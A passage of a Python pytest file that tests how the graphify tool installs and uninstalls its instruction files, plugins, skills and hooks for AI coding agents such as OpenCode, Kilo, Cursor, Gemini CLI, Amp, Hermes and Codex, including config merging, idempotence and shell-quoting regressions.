    content = (tmp_path / "AGENTS.md").read_text()
    assert content.count("## graphify") == 1


def test_agents_install_appends_to_existing(tmp_path):
    """Installs into an existing AGENTS.md without overwriting other content."""
    agents_md = tmp_path / "AGENTS.md"
    agents_md.write_text("# Existing rules\n\nDo not break things.\n")
    _agents_install(tmp_path, "codex")
    content = agents_md.read_text()
    assert "Do not break things." in content
    assert "## graphify" in content


def test_agents_uninstall_removes_section(tmp_path):
    _agents_install(tmp_path, "codex")
    _agents_uninstall(tmp_path)
    agents_md = tmp_path / "AGENTS.md"
    # File deleted when it only contained graphify section
    assert not agents_md.exists()


def test_agents_uninstall_preserves_other_content(tmp_path):
    """Uninstall keeps pre-existing content."""
    agents_md = tmp_path / "AGENTS.md"
    agents_md.write_text("# Existing rules\n\nDo not break things.\n")
    _agents_install(tmp_path, "codex")
    _agents_uninstall(tmp_path)
    assert agents_md.exists()
    content = agents_md.read_text()
    assert "Do not break things." in content
    assert "## graphify" not in content


def test_agents_uninstall_no_op_when_not_installed(tmp_path, capsys):
    _agents_uninstall(tmp_path)
    out = capsys.readouterr().out
    assert "nothing to do" in out


def test_remove_marker_section_matches_exact_heading_only(tmp_path):
    """#2062: the strip helper must match graphify's own `## graphify` heading
    exactly, never a substring inside a user's `### graphify` H3."""
    from graphify.install import _remove_marker_section
    m = "## graphify"

    # Only a user H3 mention -> no exact marker line -> None (file left untouched).
    assert _remove_marker_section("# Doc\n\n### graphify\n\nmy notes\n", m) is None
    # An inline/bullet mention is likewise not a section.
    assert _remove_marker_section("see the ## graphify bullet\n", m) is None

    # A real H2 section alongside a user H3: remove only the H2 section.
    content = "# Doc\n\n### graphify\n\nmy notes\n\n## graphify\n\ngraphify stuff\n"
    out = _remove_marker_section(content, m)
    assert out is not None
    assert "### graphify" in out and "my notes" in out
    assert not any(l.strip() == "## graphify" for l in out.splitlines())
    assert "graphify stuff" not in out

    # The section runs to the next H2 (not stopping at a `###` inside it).
    c2 = "## graphify\n\nintro\n\n### sub\n\ninner\n\n## Keep\n\nkeep me\n"
    out2 = _remove_marker_section(c2, m)
    assert "## Keep" in out2 and "keep me" in out2
    assert "inner" not in out2 and "intro" not in out2


def test_agents_uninstall_preserves_user_h3_graphify_heading(tmp_path):
    """#2062 end-to-end: uninstall strips graphify's own H2 section but leaves a
    user-authored `### graphify` H3 (and everything else) byte-intact."""
    agents_md = tmp_path / "AGENTS.md"
    agents_md.write_text(
        "# My rules\n\n"
        "### graphify\n\n"
        "My own notes on how I use graphify. Keep this.\n\n"
        "## Other\n\nUnrelated content.\n"
    )
    _agents_install(tmp_path, "codex")  # appends a genuine `## graphify` H2 section
    assert "## graphify" in agents_md.read_text()

    _agents_uninstall(tmp_path)
    content = agents_md.read_text()
    assert "### graphify" in content, "user's H3 heading was deleted (#2062)"
    assert "My own notes on how I use graphify. Keep this." in content
    assert "## Other" in content and "Unrelated content." in content
    assert not any(l.strip() == "## graphify" for l in content.splitlines())


def test_uninstall_untouched_when_only_user_h3_present(tmp_path, capsys):
    """#2062: a file with only a user `### graphify` H3 (graphify never installed)
    must be left byte-identical, not stripped."""
    agents_md = tmp_path / "AGENTS.md"
    original = "# My rules\n\n### graphify\n\nHand-written. Do not touch.\n"
    agents_md.write_text(original)
    before = agents_md.read_bytes()
    _agents_uninstall(tmp_path)
    assert agents_md.read_bytes() == before
    assert "nothing to do" in capsys.readouterr().out


# --- OpenCode plugin tests ---


def test_opencode_agents_install_writes_plugin(tmp_path):
    """opencode install writes .opencode/plugins/graphify.js."""
    _agents_install(tmp_path, "opencode")
    plugin = tmp_path / ".opencode" / "plugins" / "graphify.js"
    assert plugin.exists()
    assert "tool.execute.before" in plugin.read_text()


def test_opencode_global_install_writes_plugin_to_config_dir(tmp_path, monkeypatch):
    """A global install puts the plugin in ~/.config/opencode/plugins, where
    OpenCode loads global plugins, and writes nothing under the cwd (#3398)."""
    from graphify.install import install

    cwd = tmp_path / "some-project"
    cwd.mkdir()
    monkeypatch.chdir(cwd)

    install("opencode")

    plugin = Path.home() / ".config" / "opencode" / "plugins" / "graphify.js"
    assert "tool.execute.before" in plugin.read_text(encoding="utf-8")
    assert not (cwd / ".opencode").exists()
    assert not (Path.home() / ".config" / "opencode" / ".opencode").exists()


def test_opencode_project_install_keeps_plugin_in_project(tmp_path, monkeypatch):
    from graphify.install import install

    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    proj = tmp_path / "proj"
    proj.mkdir()

    install("opencode", project=True, project_dir=proj)

    assert (proj / ".opencode" / "plugins" / "graphify.js").exists()
    assert not (Path.home() / ".config" / "opencode" / "plugins").exists()
    assert not (elsewhere / ".opencode").exists()


def test_uninstall_all_removes_the_global_opencode_plugin(tmp_path, monkeypatch):
    from graphify.install import install, uninstall_all

    proj = tmp_path / "proj"
    proj.mkdir()
    monkeypatch.chdir(proj)
    install("opencode")
    plugin = Path.home() / ".config" / "opencode" / "plugins" / "graphify.js"
    assert plugin.exists()

    uninstall_all(proj)

    assert not plugin.exists()


def test_opencode_plugin_reminder_has_no_backticks(tmp_path):
    """The bash reminder string must not contain backticks or $(...) (regression test for #1413).

    The plugin prepends `echo "<reminder>" ; <cmd>` to the user's shell command.
    Backticks or $() inside the reminder trigger command substitution
    when the echo runs, which both corrupts tool output and silently executes
    the very graphify command we are only suggesting.
    """
    _agents_install(tmp_path, "opencode")
    plugin = tmp_path / ".opencode" / "plugins" / "graphify.js"
    body = plugin.read_text()
    # Extract the echoed reminder between the double-quotes of the REMINDER
    # string literal (the leading quote keeps the header comment out of it).
    import re

    m = re.search(r"'echo \"([^\"]*)\"", body)
    assert m, "echo reminder not found in plugin body"
    reminder = m.group(1)
    assert reminder.startswith("[graphify]")
    assert "`" not in reminder, f"backtick in reminder would trigger command substitution: {reminder!r}"
    assert "$(" not in reminder, f"$() in reminder would trigger command substitution: {reminder!r}"


def test_opencode_plugin_uses_semicolon_not_ampersand(tmp_path):
    """The reminder must be joined to the user's command with ';', not '&&'
    (#1646). Windows PowerShell 5.1 rejects '&&' as a statement separator, which
    broke the first bash command of every OpenCode session on Windows. ';' works
    in PowerShell 5.1, Bash, and POSIX shells."""
    _agents_install(tmp_path, "opencode")
    body = (tmp_path / ".opencode" / "plugins" / "graphify.js").read_text()
    # The REMINDER literal ends with the separator.
    assert '." ; \';' in body, "reminder should join with ';'"
    assert '" && ' not in body, "'&&' breaks PowerShell 5.1 (#1646)"


def test_opencode_plugin_default_export_serves_both_runtimes(tmp_path):
    """OpenCode 2 rejects a plugin without a default export that has `id` and
    `setup()` (#3554). OpenCode 1 reads `server()` from that same export and
    throws when an export with an `id` lacks it. A plain file in
    .opencode/plugins/ cannot resolve an opencode package either."""
    _agents_install(tmp_path, "opencode")
    body = (tmp_path / ".opencode" / "plugins" / "graphify.js").read_text()
    assert "export default {" in body
    assert "id: `graphify-${" in body
    assert "async setup(ctx)" in body
    assert "async server(" in body
    assert '"@opencode' not in body, "no import from an opencode package"


def _run_opencode_plugin_harness(tmp_path, body):
    """Run `body` (JavaScript) with the installed plugin imported as `plugin`,
    a second copy of the file at another path as `other`, and the helpers
    `v2(plugin, directory)` / `v1(plugin, directory)` that drive a plugin the
    way OpenCode 2 and OpenCode 1 do. Returns what `body` returns, as JSON."""
    import json as _json
    import shutil
    import subprocess

    node = shutil.which("node")
    if node is None:
        pytest.skip("node not available")

    _agents_install(tmp_path, "opencode")
    (tmp_path / "graphify-out").mkdir()
    (tmp_path / "graphify-out" / "graph.json").write_text("{}")
    (tmp_path / "empty").mkdir()
    installed = (tmp_path / ".opencode" / "plugins" / "graphify.js").read_text()
    # .mjs so node treats the copies as ES modules whatever its version.
    first = tmp_path / "project.mjs"
    second = tmp_path / "home.mjs"
    first.write_text(installed)
    second.write_text(installed)
    harness = tmp_path / "harness.mjs"
    harness.write_text(
        f"""
import * as mod from {_json.dumps(first.as_uri())};
import * as otherMod from {_json.dumps(second.as_uri())};
const plugin = mod.default;
const other = otherMod.default;
const graph = {_json.dumps(str(tmp_path))};
const empty = {_json.dumps(str(tmp_path / "empty"))};

const v2 = async (plugin, directory) => {{
  let hook;
  const registered = [];
  await plugin.setup({{
    location: {{ directory }},
    tool: {{ hook: async (name, fn) => {{ registered.push(name); hook = fn; }} }},
  }});
  const fire = (event) => {{ hook(event); return event.input.command; }};
  const run = (tool, sessionID, command) => fire({{ tool, sessionID, input: {{ command }} }});
  return {{ registered, run, fire }};
}};
const v1 = async (plugin, directory) => {{
  const hooks = await plugin.server({{ directory }});
  const fire = async (tool, output) => {{ await hooks["tool.execute.before"]({{ tool }}, output); return output.args.command; }};
  return Object.assign((tool, command) => fire(tool, {{ args: {{ command }} }}), {{ fire }});
}};

const result = await (async () => {{
{body}
}})();
console.log(JSON.stringify({{ exports: Object.keys(mod), ...result }}));
"""
    )
    result = subprocess.run([node, str(harness)], capture_output=True, text=True, timeout=60)
    assert result.returncode == 0, result.stderr
    return _json.loads(result.stdout)


def _opencode_reminded(command):
    return command.startswith('echo "[graphify] ') and command.endswith('" ; ls')


def test_opencode_plugin_prepends_the_reminder_on_opencode_2(tmp_path):
    """OpenCode 2 calls `setup(ctx)`; the command tool is "shell" and the
    reminder goes out once per session."""
    seen = _run_opencode_plugin_harness(tmp_path, """
  const two = await v2(plugin, graph);
  return {
    registered: two.registered,
    commands: [
      two.run("read", "a", "ls"),
      two.run("shell", "a", "ls"),
      two.run("shell", "a", "ls"),
      two.run("shell", "b", "ls"),
    ],
    no_command: two.run("shell", "c") ?? null,
    no_graph: (await v2(plugin, empty)).run("shell", "d", "ls"),
  };
""")
    assert seen["exports"] == ["default"]
    assert seen["registered"] == ["execute.before"]
    untouched, first, again, other_session = seen["commands"]
    assert untouched == "ls" and again == "ls"
    assert _opencode_reminded(first) and _opencode_reminded(other_session)
    assert seen["no_command"] is None
    assert seen["no_graph"] == "ls"


def test_opencode_plugin_prepends_the_reminder_on_opencode_1(tmp_path):
    """OpenCode 1 calls `server()`; the command tool is "bash" and the reminder
    goes out once per project directory."""
    seen = _run_opencode_plugin_harness(tmp_path, """
  const one = await v1(plugin, graph);
  const bare = { args: {} };
  await one.fire("bash", bare);
  return {
    no_command: "command" in bare.args,
    commands: [await one("read", "ls"), await one("bash", "ls"), await one("bash", "ls")],
    no_graph: await (await v1(plugin, empty))("bash", "ls"),
  };
""")
    assert seen["no_command"] is False
    untouched, first, again = seen["commands"]
    assert untouched == "ls" and again == "ls"
    assert _opencode_reminded(first)
    assert seen["no_graph"] == "ls"


def test_opencode_plugin_copies_in_two_directories_do_not_collide(tmp_path):
    """`graphify opencode install` run in ~ and again in a project leaves two
    copies that OpenCode loads together. OpenCode 2 fails the second plugin
    with the same id ("Duplicate plugin ID"), so each copy needs its own id,
    and together they must still add the reminder only once."""
    seen = _run_opencode_plugin_harness(tmp_path, """
  const [a, b] = [await v2(plugin, graph), await v2(other, graph)];
  const event = { tool: "shell", sessionID: "s", input: { command: "ls" } };
  a.fire(event);
  b.fire(event);
  const [c, d] = [await v1(plugin, graph), await v1(other, graph)];
  const output = { args: { command: "ls" } };
  await c.fire("bash", output);
  await d.fire("bash", output);
  return { ids: [plugin.id, other.id], v2: event.input.command, v1: output.args.command };
""")
    first, second = seen["ids"]
    assert first != second
    assert first.startswith("graphify-") and second.startswith("graphify-")
    assert _opencode_reminded(seen["v2"]) and seen["v2"].count("[graphify]") == 1
    assert _opencode_reminded(seen["v1"]) and seen["v1"].count("[graphify]") == 1


def test_opencode_agents_install_does_not_register_plugin_in_config(tmp_path):
    """opencode install leaves opencode.json alone. OpenCode loads every file in
    .opencode/plugins/ on its own, and OpenCode 2 reads the bare path older
    releases registered as an npm package name and fails to install it (#3732)."""
    _agents_install(tmp_path, "opencode")
    assert not (tmp_path / ".opencode" / "opencode.json").exists()


def test_opencode_agents_install_keeps_existing_config(tmp_path):
    """opencode install preserves an existing .opencode/opencode.json."""
    import json as _json

    config_file = tmp_path / ".opencode" / "opencode.json"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    config_file.write_text(_json.dumps({"model": "claude-opus-4-5", "plugin": []}))
    _agents_install(tmp_path, "opencode")
    assert _json.loads(config_file.read_text()) == {"model": "claude-opus-4-5", "plugin": []}


@pytest.mark.parametrize("key", ["plugin", "plugins"])
def test_opencode_agents_install_drops_the_entry_an_older_release_wrote(tmp_path, key):
    """The bare-path entry goes, under the OpenCode 1 key or the OpenCode 2 one;
    other plugins and other keys stay."""
    import json as _json

    config_file = tmp_path / ".opencode" / "opencode.json"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    config_file.write_text(_json.dumps({
        "model": "claude-opus-4-5",
        key: [".opencode/plugins/graphify.js", "opencode-other-plugin"],
    }))
    _agents_install(tmp_path, "opencode")
    assert _json.loads(config_file.read_text()) == {
        "model": "claude-opus-4-5",
        key: ["opencode-other-plugin"],
    }


def test_opencode_agents_install_leaves_unreadable_config_alone(tmp_path, capsys):
    """A config that is not plain JSON (OpenCode accepts comments) is not
    rewritten, which would drop the comments. The user is told what to remove."""
    config_file = tmp_path / ".opencode" / "opencode.json"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    config_file.write_text('{ // my settings\n  "plugin": [".opencode/plugins/graphify.js"]\n}')
    before = config_file.read_text()
    _agents_install(tmp_path, "opencode")
    assert config_file.read_text() == before
    out = capsys.readouterr().out
    assert 'remove ".opencode/plugins/graphify.js" from its plugin list by hand' in out


@pytest.mark.parametrize("body", ['[".opencode/plugins/graphify.js"]', '{"plugin": ".opencode/plugins/graphify.js"}'])
def test_opencode_agents_install_leaves_an_unexpected_config_shape_alone(tmp_path, body):
    config_file = tmp_path / ".opencode" / "opencode.json"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    config_file.write_text(body)
    _agents_install(tmp_path, "opencode")
    assert config_file.read_text() == body


def test_opencode_config_rewrite_keeps_non_ascii_values_readable(tmp_path):
    import json as _json

    config_file = tmp_path / ".opencode" / "opencode.json"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    config_file.write_text(
        _json.dumps({"username": "Zoë", "plugin": [".opencode/plugins/graphify.js"]}, ensure_ascii=False),
        encoding="utf-8",
    )
    _agents_install(tmp_path, "opencode")
    text = config_file.read_text(encoding="utf-8")
    assert _json.loads(text) == {"username": "Zoë"}
    assert "Zoë" in text


def test_opencode_agents_uninstall_removes_plugin(tmp_path):
    """opencode uninstall removes the plugin file and the opencode.json entry
    an older release registered it with."""
    import json as _json

    _agents_install(tmp_path, "opencode")
    config_file = tmp_path / ".opencode" / "opencode.json"
    config_file.write_text(_json.dumps({"plugin": [".opencode/plugins/graphify.js"]}))
    _agents_uninstall(tmp_path, platform="opencode")
    plugin = tmp_path / ".opencode" / "plugins" / "graphify.js"
    assert not plugin.exists()
    assert _json.loads(config_file.read_text()) == {}


def test_kilo_agents_install_writes_agents_md(tmp_path):
    _agents_install(tmp_path, "kilo")
    assert (tmp_path / "AGENTS.md").exists()


def test_kilo_agents_install_writes_plugin(tmp_path):
    _agents_install(tmp_path, "kilo")
    plugin = tmp_path / ".kilo" / "plugins" / "graphify.js"
    assert plugin.exists()
    assert "tool.execute.before" in plugin.read_text()


def test_kilo_agents_install_registers_plugin_in_config(tmp_path):
    import json as _json

    _agents_install(tmp_path, "kilo")
    config_file = tmp_path / ".kilo" / "kilo.json"
    assert config_file.exists()
    config = _json.loads(config_file.read_text())
    assert (
        tmp_path / ".kilo" / "plugins" / "graphify.js"
    ).resolve().as_uri() in config.get("plugin", [])


def test_kilo_agents_install_merges_existing_config(tmp_path):
    import json as _json

    config_file = tmp_path / ".kilo" / "kilo.json"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    config_file.write_text(
        _json.dumps({"model": "anthropic/claude-sonnet", "plugin": []})
    )
    _agents_install(tmp_path, "kilo")
    config = _json.loads(config_file.read_text())
    assert config["model"] == "anthropic/claude-sonnet"
    assert (
        tmp_path / ".kilo" / "plugins" / "graphify.js"
    ).resolve().as_uri() in config["plugin"]


def test_kilo_agents_install_preserves_existing_jsonc_config(tmp_path):
    import json as _json

    config_file = tmp_path / ".kilo" / "kilo.jsonc"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    original = """// user comment\n{\n  // preferred model\n  \"model\": \"anthropic/claude-haiku\",\n  \"plugin\": []\n}\n"""
    config_file.write_text(original)
    _agents_install(tmp_path, "kilo")
    json_file = tmp_path / ".kilo" / "kilo.json"
    config = _json.loads(json_file.read_text())
    assert config["model"] == "anthropic/claude-haiku"
    assert (
        tmp_path / ".kilo" / "plugins" / "graphify.js"
    ).resolve().as_uri() in config["plugin"]
    assert config_file.read_text() == original


def test_kilo_agents_uninstall_preserves_existing_jsonc_config(tmp_path):
    import json as _json

    config_file = tmp_path / ".kilo" / "kilo.jsonc"
    config_file.parent.mkdir(parents=True, exist_ok=True)
    original = """// user comment\n{\n  \"model\": \"anthropic/claude-haiku\",\n  \"plugin\": []\n}\n"""
    config_file.write_text(original)

    _agents_install(tmp_path, "kilo")
    _agents_uninstall(tmp_path, platform="kilo")

    json_file = tmp_path / ".kilo" / "kilo.json"
    config = _json.loads(json_file.read_text())
    assert config_file.read_text() == original
    assert (
        tmp_path / ".kilo" / "plugins" / "graphify.js"
    ).resolve().as_uri() not in config.get("plugin", [])


def test_kilo_agents_install_idempotent(tmp_path):
    import json as _json

    _agents_install(tmp_path, "kilo")
    _agents_install(tmp_path, "kilo")
    content = (tmp_path / "AGENTS.md").read_text()
    config = _json.loads((tmp_path / ".kilo" / "kilo.json").read_text())
    plugin_uri = (tmp_path / ".kilo" / "plugins" / "graphify.js").resolve().as_uri()
    assert content.count("## graphify") == 1
    assert config["plugin"].count(plugin_uri) == 1


def test_kilo_install_writes_global_and_project_artifacts(tmp_path):
    home_dir = tmp_path / "home"
    project_dir = tmp_path / "project"
    project_dir.mkdir()
    home_dir.mkdir()
    _kilo_install(project_dir, home_dir)
    assert (home_dir / ".config" / "kilo" / "skills" / "graphify" / "SKILL.md").exists()
    assert (home_dir / ".config" / "kilo" / "command" / "graphify.md").exists()
    assert (project_dir / "AGENTS.md").exists()
    assert (project_dir / ".kilo" / "plugins" / "graphify.js").exists()


def test_kilo_uninstall_removes_plugin_registration_and_command(tmp_path):
    import json as _json

    home_dir = tmp_path / "home"
    project_dir = tmp_path / "project"
    project_dir.mkdir()
    home_dir.mkdir()
    _kilo_install(project_dir, home_dir)
    _kilo_uninstall(project_dir, home_dir)
    assert not (home_dir / ".config" / "kilo" / "command" / "graphify.md").exists()
    # The whole skill dir, references/ included, not only SKILL.md.
    assert not (home_dir / ".config" / "kilo" / "skills" / "graphify").exists()
    assert not (project_dir / ".kilo" / "plugins" / "graphify.js").exists()
    config_file = project_dir / ".kilo" / "kilo.json"
    if config_file.exists():
        config = _json.loads(config_file.read_text())
        assert (
            project_dir / ".kilo" / "plugins" / "graphify.js"
        ).resolve().as_uri() not in config.get("plugin", [])


# ── Cursor ────────────────────────────────────────────────────────────────────


def test_cursor_install_writes_rule(tmp_path):
    """cursor install writes .cursor/rules/graphify.mdc."""
    from graphify.__main__ import _cursor_install

    _cursor_install(tmp_path)
    rule = tmp_path / ".cursor" / "rules" / "graphify.mdc"
    assert rule.exists()
    content = rule.read_text()
    assert "alwaysApply: true" in content
    assert "graphify-out/GRAPH_REPORT.md" in content


def test_cursor_install_idempotent(tmp_path):
    """cursor install does not overwrite an existing rule file."""
    from graphify.__main__ import _cursor_install

    _cursor_install(tmp_path)
    rule = tmp_path / ".cursor" / "rules" / "graphify.mdc"
    original = rule.read_text()
    _cursor_install(tmp_path)
    assert rule.read_text() == original


def test_cursor_uninstall_removes_rule(tmp_path):
    """cursor uninstall removes the rule file."""
    from graphify.__main__ import _cursor_install, _cursor_uninstall

    _cursor_install(tmp_path)
    _cursor_uninstall(tmp_path)
    rule = tmp_path / ".cursor" / "rules" / "graphify.mdc"
    assert not rule.exists()


def test_cursor_uninstall_noop_if_not_installed(tmp_path):
    """cursor uninstall does nothing if rule was never written."""
    from graphify.__main__ import _cursor_uninstall

    _cursor_uninstall(tmp_path)  # should not raise


# ── Gemini CLI ────────────────────────────────────────────────────────────────


def test_gemini_install_writes_gemini_md(tmp_path):
    from graphify.__main__ import gemini_install

    gemini_install(tmp_path)
    md = tmp_path / "GEMINI.md"
    assert md.exists()
    assert "graphify-out/GRAPH_REPORT.md" in md.read_text()


def test_gemini_install_writes_hook(tmp_path):
    import json as _json
    from graphify.__main__ import gemini_install

    gemini_install(tmp_path)
    settings = _json.loads((tmp_path / ".gemini" / "settings.json").read_text())
    hooks = settings["hooks"]["BeforeTool"]
    assert any("graphify" in str(h) for h in hooks)


def test_gemini_install_idempotent(tmp_path):
    from graphify.__main__ import gemini_install

    gemini_install(tmp_path)
    gemini_install(tmp_path)
    md = tmp_path / "GEMINI.md"
    assert md.read_text().count("## graphify") == 1


def test_gemini_install_merges_existing_gemini_md(tmp_path):
    from graphify.__main__ import gemini_install

    (tmp_path / "GEMINI.md").write_text("# My project rules\n")
    gemini_install(tmp_path)
    content = (tmp_path / "GEMINI.md").read_text()
    assert "# My project rules" in content
    assert "graphify-out/GRAPH_REPORT.md" in content


def test_gemini_install_writes_gemini_md_without_newline_translation(tmp_path, monkeypatch):
    """#3668: same CRLF issue as _register_always_on_block, here in the
    GEMINI.md write. Path.write_text opens in text mode, which on Windows
    would turn a pre-existing bare-LF GEMINI.md's WHOLE content into CRLF
    just to merge in a few lines. Checks the call was made correctly rather
    than depending on the host OS's own newline handling."""
    from graphify.__main__ import gemini_install

    gemini_md = tmp_path / "GEMINI.md"
    gemini_md.write_text("# My project rules\n", encoding="utf-8")

    calls: list[dict] = []
    orig_write_text = Path.write_text

    def _tracking_write_text(self, *args, **kwargs):
        if self == gemini_md:
            calls.append(kwargs)
        return orig_write_text(self, *args, **kwargs)

    monkeypatch.setattr(Path, "write_text", _tracking_write_text)

    gemini_install(tmp_path)

    assert calls, "write_text should have been called for GEMINI.md"
    assert calls[-1].get("newline") == "", (
        f"write_text must pass newline='' so the rest of the file's line "
        f"endings are never translated; got kwargs {calls[-1]!r}"
    )


def test_gemini_uninstall_removes_section(tmp_path):
    from graphify.__main__ import gemini_install, gemini_uninstall

    gemini_install(tmp_path)
    gemini_uninstall(tmp_path)
    md = tmp_path / "GEMINI.md"
    assert not md.exists()


def test_gemini_uninstall_removes_hook(tmp_path):
    import json as _json
    from graphify.__main__ import gemini_install, gemini_uninstall

    gemini_install(tmp_path)
    gemini_uninstall(tmp_path)
    settings_path = tmp_path / ".gemini" / "settings.json"
    if settings_path.exists():
        settings = _json.loads(settings_path.read_text())
        hooks = settings.get("hooks", {}).get("BeforeTool", [])
        assert not any("graphify" in str(h) for h in hooks)


def test_gemini_uninstall_noop_if_not_installed(tmp_path):
    from graphify.__main__ import gemini_uninstall

    gemini_uninstall(tmp_path)  # should not raise


def test_amp_user_install_lands_in_config_agents(tmp_path, monkeypatch):
    """`graphify amp install` (user scope) must drop the skill into an Amp search
    root: ~/.config/agents/skills, not the old ~/.amp/skills."""
    from graphify.__main__ import main

    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    monkeypatch.setattr(sys, "argv", ["graphify", "amp", "install"])
    with patch("graphify.__main__.Path.home", return_value=home):
        main()

    correct = home / ".config" / "agents" / "skills" / "graphify" / "SKILL.md"
    old = home / ".amp" / "skills" / "graphify" / "SKILL.md"
    assert correct.exists(), f"amp skill missing from Amp search root {correct}"
    assert not old.exists(), f"amp skill must not land at the unsearched {old}"
    # AGENTS.md still written in the project for the always-on rules.
    assert (project / "AGENTS.md").exists()


def test_amp_install_cleans_legacy_amp_skills_dir(tmp_path, monkeypatch):
    """A pre-fix ~/.amp/skills/graphify install is removed on the next install."""
    from graphify.__main__ import main

    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    legacy = home / ".amp" / "skills" / "graphify"
    legacy.mkdir(parents=True)
    (legacy / "SKILL.md").write_text("old amp skill", encoding="utf-8")
    monkeypatch.chdir(project)
    monkeypatch.setattr(sys, "argv", ["graphify", "amp", "install"])
    with patch("graphify.__main__.Path.home", return_value=home):
        main()

    assert not legacy.exists(), "legacy ~/.amp/skills/graphify should be cleaned up"
    assert (home / ".config" / "agents" / "skills" / "graphify" / "SKILL.md").exists()


def test_amp_user_uninstall_removes_skill_and_agents(tmp_path, monkeypatch):
    """`graphify amp uninstall` removes the user-scope skill and AGENTS.md section."""
    from graphify.__main__ import main

    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    with patch("graphify.__main__.Path.home", return_value=home):
        monkeypatch.setattr(sys, "argv", ["graphify", "amp", "install"])
        main()
        skill = home / ".config" / "agents" / "skills" / "graphify" / "SKILL.md"
        assert skill.exists()

        monkeypatch.setattr(sys, "argv", ["graphify", "amp", "uninstall"])
        main()

    assert not skill.exists()
    assert not (home / ".config" / "agents" / "skills").exists()
    assert not (project / "AGENTS.md").exists()


def test_amp_project_install_lands_in_dot_agents(tmp_path, monkeypatch):
    """Project-scope amp install lands in .agents/skills, an Amp project search root."""
    from graphify.__main__ import main

    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    monkeypatch.setattr(sys, "argv", ["graphify", "amp", "install", "--project"])
    with patch("graphify.__main__.Path.home", return_value=home):
        main()

    assert (project / ".agents" / "skills" / "graphify" / "SKILL.md").exists()
    assert not (project / ".amp" / "skills" / "graphify" / "SKILL.md").exists()
    assert (project / "AGENTS.md").exists()
    # User scope untouched.
    assert not (home / ".config" / "agents" / "skills" / "graphify" / "SKILL.md").exists()


def test_uninstall_all_removes_amp_user_skill(tmp_path, monkeypatch):
    """The user-scope `graphify uninstall` enumeration removes the amp skill."""
    from graphify.__main__ import main

    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    with patch("graphify.__main__.Path.home", return_value=home):
        monkeypatch.setattr(sys, "argv", ["graphify", "amp", "install"])
        main()
        skill = home / ".config" / "agents" / "skills" / "graphify" / "SKILL.md"
        assert skill.exists()

        monkeypatch.setattr(sys, "argv", ["graphify", "uninstall"])
        main()

    assert not skill.exists()


def test_hermes_skill_destination_windows_uses_localappdata():
    """#1403: on Windows, Hermes scans %LOCALAPPDATA%\\hermes\\skills, so the global
    skill must land there — not ~/.hermes/skills (the POSIX path)."""
    from graphify.__main__ import _platform_skill_destination
    with patch("graphify.__main__.platform.system", return_value="Windows"), \
         patch.dict(os.environ, {"LOCALAPPDATA": str(Path("/tmp/AppDataLocal"))}):
        dst = _platform_skill_destination("hermes", project=False)
    assert dst == Path("/tmp/AppDataLocal") / "hermes" / "skills" / "graphify" / "SKILL.md", dst


def test_hermes_skill_destination_posix_uses_home():
    """Non-Windows hermes destination is unchanged (~/.hermes/skills)."""
    from graphify.__main__ import _platform_skill_destination
    with patch("graphify.__main__.platform.system", return_value="Linux"):
        dst = _platform_skill_destination("hermes", project=False)
    assert dst.as_posix().endswith(".hermes/skills/graphify/SKILL.md"), dst


def _cli_dispatched_commands() -> set[str]:
    """Subcommand names the CLI actually dispatches.

    `graphify`'s dispatcher is an `elif cmd == "..."` chain rather than a declarative
    table, so the set is read back out of the source. Used to prove a hook command
    written by an installer is not a stale/renamed subcommand (#2165).
    """
    import re
    from graphify import cli

    source = Path(cli.__file__).read_text(encoding="utf-8")
    names = set(re.findall(r'cmd\s*==\s*"([a-z0-9][a-z0-9-]*)"', source))
    names |= {
        m
        for group in re.findall(r'cmd\s+in\s+\(([^)]*)\)', source)
        for m in re.findall(r'"([a-z0-9][a-z0-9-]*)"', group)
    }
    return names


def test_codex_hook_command_is_a_real_cli_subcommand(tmp_path):
    """#2165: the PreToolUse command in .codex/hooks.json must be a command the CLI
    dispatches, so a renamed subcommand can never leave a permanently dead hook.

    `hook-check` is intentionally a no-op on Codex (Codex Desktop rejects
    additionalContext on PreToolUse), but it must still be a *recognized* command --
    an unrecognized one exits non-zero and would break every Bash tool call.
    """
    import json
    import shlex

    from graphify.install import _install_codex_hook

    _install_codex_hook(tmp_path)
    hooks = json.loads((tmp_path / ".codex" / "hooks.json").read_text(encoding="utf-8"))

    entries = [
        h
        for group in hooks["hooks"]["PreToolUse"]
        for h in group["hooks"]
        if "graphify" in h.get("command", "")
    ]
    assert entries, "codex install must register a graphify PreToolUse hook"

    dispatched = _cli_dispatched_commands()
    assert "hook-check" in dispatched, "sanity: parser must find known commands"

    for entry in entries:
        # command is "<abs exe path> <subcommand> [args...]" and the exe path is
        # double-quoted when it contains spaces (parity with the claude/gemini
        # hooks), so split the way a shell would.
        parts = shlex.split(entry["command"])
        subcommand = parts[1] if len(parts) > 1 else ""
        assert subcommand in dispatched, (
            f"codex hook registers {subcommand!r}, which the CLI does not dispatch "
            f"(#2165). Known commands: {sorted(dispatched)}"
        )


def test_hook_commands_quote_a_spaced_resolved_exe(tmp_path, monkeypatch):
    """A resolved install path containing spaces must be double-quoted in every
    hook command, whatever shell runs it (Git Bash on Windows, cmd.exe, sh on
    POSIX): unquoted, the shell word-splits the command at the first space and
    the guard can never fire (#522/#1987 follow-up).

    The claude and gemini hooks already quoted since their #522 fix; codex was
    missed. shlex parsing proves the old unquoted codex form failed:
    ``shlex.split("C:/Program Files/.../graphify.EXE hook-check")`` starts at
    ``'C:/Program'`` instead of the exe.
    """
    import json
    import shlex

    from graphify.install import (
        _claude_pretooluse_hooks,
        _gemini_hook,
        _install_codex_hook,
        _is_graphify_hook_command,
    )

    spaced_exe = "C:/Program Files/Graphify/graphify.EXE"
    monkeypatch.setattr(
        "graphify.install._resolve_graphify_exe", lambda project=False: spaced_exe
    )

    _install_codex_hook(tmp_path)
